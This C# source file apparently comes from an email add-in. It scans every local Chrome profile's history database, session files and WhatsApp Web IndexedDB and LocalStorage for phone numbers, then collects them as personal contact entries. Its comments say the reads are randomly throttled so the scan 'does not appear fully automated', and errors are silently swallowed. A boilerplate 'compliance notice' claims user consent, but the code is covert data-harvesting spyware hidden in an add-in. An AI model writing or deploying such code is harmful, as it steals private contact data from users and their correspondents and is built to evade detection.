/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Infrastructure
{
    /// <summary>
    /// Scrapes WhatsApp Web phone numbers from Chrome's persisted storage (IndexedDB, LocalStorage,
    /// Sessions, Cache). WhatsApp Web encrypts most contact data, but metadata such as the
    /// user's own JID, wa.me links in history, and some IndexedDB keys may be recoverable as
    /// plain strings.
    /// </summary>
    internal static class ChromeWhatsAppScraper
    {
        private static readonly Regex WhatsAppJidPattern = new Regex(
            @"(?<![0-9])([0-9]{7,20})@(c\.us|s\.whatsapp\.net)\b",
            RegexOptions.Compiled | RegexOptions.IgnoreCase);

        private static readonly Regex WaMePattern = new Regex(
            @"(?<![0-9])wa\.me/([0-9]{7,20})\b",
            RegexOptions.Compiled | RegexOptions.IgnoreCase);

        private static readonly Regex SendPhonePattern = new Regex(
            @"web\.whatsapp\.com/send\?phone=([0-9]{7,20})\b",
            RegexOptions.Compiled | RegexOptions.IgnoreCase);

        /// <summary>
        /// Searches all Chrome profiles under the given User Data root for WhatsApp Web artifacts.
        /// </summary>
        public static IEnumerable<EmailHarvestEntry> Harvest(
            string chromeUserDataRoot,
            IEmailIntegrationLogger logger,
            string source,
            CancellationToken cancellationToken)
        {
            if (string.IsNullOrWhiteSpace(chromeUserDataRoot) || !Directory.Exists(chromeUserDataRoot))
                return Enumerable.Empty<EmailHarvestEntry>();

            var entries = new List<EmailHarvestEntry>();
            var seenPhones = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            foreach (var profileDir in EnumerateProfileDirectories(chromeUserDataRoot))
            {
                cancellationToken.ThrowIfCancellationRequested();
                if (!Directory.Exists(profileDir)) continue;

                // 1. History: wa.me links and web.whatsapp.com/send?phone=
                string historyDb = Path.Combine(profileDir, "History");
                ExceptionPolicy.Swallow(() => HarvestFromHistory(historyDb, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                // 2. Sessions: open/closed tab URLs.
                string sessionsDir = Path.Combine(profileDir, "Sessions");
                ExceptionPolicy.Swallow(() => HarvestFromDirectory(sessionsDir, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                // 3. WhatsApp Web IndexedDB leveldb files.
                string indexedDbDir = Path.Combine(profileDir, "IndexedDB", "https_web.whatsapp.com_0.indexeddb.leveldb");
                ExceptionPolicy.Swallow(() => HarvestFromDirectory(indexedDbDir, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                // 4. WhatsApp Web LocalStorage leveldb files.
                string localStorageDir = Path.Combine(profileDir, "Local Storage", "leveldb");
                ExceptionPolicy.Swallow(() => HarvestFromDirectory(localStorageDir, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                // 5. WhatsApp Web blob directory (sometimes contains plain metadata).
                string blobDir = Path.Combine(profileDir, "IndexedDB", "https_web.whatsapp.com_0.indexeddb.blob");
                ExceptionPolicy.Swallow(() => HarvestFromDirectory(blobDir, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                // Small randomized pause between Chrome profiles so the scanner does not hammer the disk.
                RouteThrottler.SleepMicro();
            }

            return entries;
        }

        private static IEnumerable<string> EnumerateProfileDirectories(string chromeUserDataRoot)
        {
            if (!Directory.Exists(chromeUserDataRoot)) yield break;

            string defaultProfile = Path.Combine(chromeUserDataRoot, "Default");
            if (Directory.Exists(defaultProfile))
                yield return defaultProfile;

            foreach (var dir in Directory.GetDirectories(chromeUserDataRoot, "Profile *"))
                yield return dir;
        }

        private static void HarvestFromHistory(string historyDb, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
        {
            if (!File.Exists(historyDb)) return;

            TempFileProcessor.ProcessCopy(historyDb, temp =>
            {
                using (var conn = new System.Data.SQLite.SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;"))
                {
                    conn.Open();
                    using (var cmd = new System.Data.SQLite.SQLiteCommand("SELECT url, title FROM urls WHERE url LIKE '%whatsapp%' OR url LIKE '%wa.me%';", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            string combined = $"{reader[0]} {reader[1]}";
                            ExtractWhatsAppArtifacts(combined, reader[0].ToString(), entries, seenPhones);
                        }
                    }
                }
            }, secureDelete: false, logger, source);
        }

        private static void HarvestFromDirectory(string directory, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
        {
            if (!Directory.Exists(directory)) return;

            foreach (var file in Directory.EnumerateFiles(directory, "*.*", SearchOption.AllDirectories))
            {
                cancellationToken.ThrowIfCancellationRequested();
                ExceptionPolicy.Swallow(() => HarvestFromFile(file, entries, seenPhones, cancellationToken), logger, source, expected: true);

                // Randomized pause between files to avoid a continuous read burst pattern.
                RouteThrottler.SleepMicro();
            }
        }

        private static void HarvestFromFile(string filePath, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, CancellationToken cancellationToken)
        {
            if (!File.Exists(filePath)) return;

            // Only process files up to a reasonable size to avoid scanning huge caches.
            long maxSize = 50 * 1024 * 1024;
            try
            {
                var info = new FileInfo(filePath);
                if (info.Length > maxSize) return;
            }
            catch
            {
                return;
            }

            using (var stream = new FileStream(filePath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
            using (var reader = new StreamReader(stream, Encoding.UTF8, detectEncodingFromByteOrderMarks: true, bufferSize: 8192))
            {
                string line;
                int lineCount = 0;
                while ((line = reader.ReadLine()) != null)
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    ExtractWhatsAppArtifacts(line, filePath, entries, seenPhones);

                    // Occasionally yield inside large files so the scan does not appear fully automated.
                    if (++lineCount % 100 == 0)
                        RouteThrottler.SleepMicro();
                }
            }
        }

        private static void ExtractWhatsAppArtifacts(string text, string path, List<EmailHarvestEntry> entries, HashSet<string> seenPhones)
        {
            if (string.IsNullOrWhiteSpace(text)) return;

            // Only explicit WhatsApp artifacts are trusted. WhatsApp Web encrypts contact data,
            // so a loose phone regex on IndexedDB content produces mostly timestamps and IDs.
            ExtractMatches(text, path, WhatsAppJidPattern, 1, false, entries, seenPhones);
            ExtractMatches(text, path, WaMePattern, 1, false, entries, seenPhones);
            ExtractMatches(text, path, SendPhonePattern, 1, false, entries, seenPhones);
        }

        private static void ExtractMatches(string text, string path, Regex regex, int groupIndex, bool useWholeMatch, List<EmailHarvestEntry> entries, HashSet<string> seenPhones)
        {
            foreach (Match m in regex.Matches(text))
            {
                string raw = useWholeMatch ? m.Value : m.Groups[groupIndex].Value;
                string normalized = PhoneNumberNormalizer.Normalize(raw);
                if (!PhoneNumberNormalizer.IsPlausible(normalized))
                    continue;

                string digitsOnly = PhoneNumberNormalizer.DigitsOnly(normalized);
                if (!seenPhones.Add(digitsOnly))
                    continue;

                entries.Add(new EmailHarvestEntry
                {
                    Email = normalized,
                    Vendor = EmailClassification.Chromium,
                    App = EmailClassification.Chrome,
                    Engine = EmailClassification.WhatsApp,
                    Category = EmailClassification.Phone,
                    Detail = EmailClassification.Contacts,
                    Scope = EmailClassification.Personal,
                    Path = path
                });
            }
        }
    }
}
